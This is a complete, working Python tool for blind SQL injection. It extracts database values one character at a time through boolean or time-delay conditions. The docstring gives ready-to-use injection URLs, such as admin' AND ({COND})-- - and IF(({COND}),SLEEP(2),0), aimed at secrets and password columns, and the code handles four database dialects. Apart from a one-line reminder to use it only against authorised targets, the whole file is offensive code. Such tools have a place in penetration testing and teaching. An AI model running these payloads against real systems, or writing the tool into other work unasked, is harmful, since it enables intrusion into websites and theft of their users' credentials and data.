#!/usr/bin/env python3
"""blind_extractor.py - generic boolean/time-based blind data extraction with binary search.

You supply: a request template containing {COND}, and how to recognise TRUE.
The script asks "is char i > N?" questions and rebuilds the string, ~7 requests/char.

Usage
    # boolean: TRUE when the response contains a marker
    python3 blind_extractor.py "http://t/check?u=admin' AND ({COND})-- -" \\
        --expr "(SELECT secret FROM vault)" --true-if-contains '"available":false'

    # time-based (MySQL syntax shown): TRUE when the response is slow
    python3 blind_extractor.py "http://t/item?id=1 AND IF(({COND}),SLEEP(2),0)" \\
        --expr "(SELECT password FROM users LIMIT 1)" --time 2 --dialect mysql

Dialects change the substring/ord/length functions:
    sqlite  : length(), unicode(substr(x,i,1))
    mysql   : length(), ascii(substring(x,i,1))
    postgres: length(), ascii(substring(x from i for 1))
    mssql   : len(), ascii(substring(x,i,1))

Only use against authorised targets.
"""
from __future__ import annotations

import argparse
import sys
import time
import urllib.parse

try:
    import requests
except ImportError:  # pragma: no cover
    sys.exit("requests is required: pip install requests")

DIALECTS = {
    "sqlite": ("length({x})", "unicode(substr({x},{i},1))"),
    "mysql": ("length({x})", "ascii(substring({x},{i},1))"),
    "postgres": ("length({x})", "ascii(substring({x} from {i} for 1))"),
    "mssql": ("len({x})", "ascii(substring({x},{i},1))"),
}


class Oracle:
    def __init__(self, a):
        self.a = a
        self.count = 0
        self.s = requests.Session()

    def ask(self, cond: str) -> bool:
        self.count += 1
        a = self.a
        inj = urllib.parse.quote(cond, safe="") if a.encode else cond
        url = a.template.replace("{COND}", inj)
        data = a.data.replace("{COND}", inj) if a.data else None
        t0 = time.perf_counter()
        try:
            r = self.s.request(a.method, url, data=data, timeout=a.timeout,
                               headers={"Content-Type": "application/x-www-form-urlencoded"} if data else None)
        except requests.Timeout:
            return bool(a.time)
        dt = time.perf_counter() - t0
        if a.time:
            return dt >= a.time * 0.8
        if a.true_if_contains:
            return a.true_if_contains in r.text
        if a.false_if_contains:
            return a.false_if_contains not in r.text
        if a.true_status:
            return r.status_code == a.true_status
        raise SystemExit("choose --true-if-contains, --false-if-contains, --true-status or --time")


def extract(o: Oracle, expr: str, dialect: str, max_len: int, lo_c=32, hi_c=126) -> str:
    len_f, char_f = DIALECTS[dialect]
    if not o.ask("1=1") or o.ask("1=2"):
        raise SystemExit("oracle not calibrated: 1=1 should be TRUE and 1=2 FALSE. Check the template.")
    lo, hi = 0, max_len
    while lo < hi:                       # binary search the length too
        mid = (lo + hi) // 2
        if o.ask(f"{len_f.format(x=expr)}>{mid}"):
            lo = mid + 1
        else:
            hi = mid
    n = lo
    print(f"[i] length = {n}", file=sys.stderr)
    out = ""
    for i in range(1, n + 1):
        lo, hi = lo_c, hi_c
        while lo < hi:
            mid = (lo + hi) // 2
            if o.ask(f"{char_f.format(x=expr, i=i)}>{mid}"):
                lo = mid + 1
            else:
                hi = mid
        out += chr(lo)
        print(f"\r[i] {out}", end="", file=sys.stderr, flush=True)
    print(file=sys.stderr)
    return out


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(description=__doc__.split("\n\n")[0],
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("template", help="URL containing {COND}")
    ap.add_argument("--expr", required=True, help="SQL expression to extract")
    ap.add_argument("--dialect", choices=DIALECTS, default="sqlite")
    ap.add_argument("-X", "--method", default="GET")
    ap.add_argument("-d", "--data", help="POST body containing {COND}")
    ap.add_argument("--true-if-contains")
    ap.add_argument("--false-if-contains")
    ap.add_argument("--true-status", type=int)
    ap.add_argument("--time", type=float, help="seconds of delay that means TRUE")
    ap.add_argument("--max-len", type=int, default=256)
    ap.add_argument("--no-encode", dest="encode", action="store_false")
    ap.add_argument("--timeout", type=float, default=15)
    a = ap.parse_args(argv)
    if "{COND}" not in a.template + (a.data or ""):
        ap.error("template or --data must contain {COND}")
    o = Oracle(a)
    t0 = time.time()
    val = extract(o, a.expr, a.dialect, a.max_len)
    print(val)
    print(f"[i] {o.count} requests in {time.time() - t0:.1f}s", file=sys.stderr)
    return 0


if __name__ == "__main__":
    sys.exit(main())
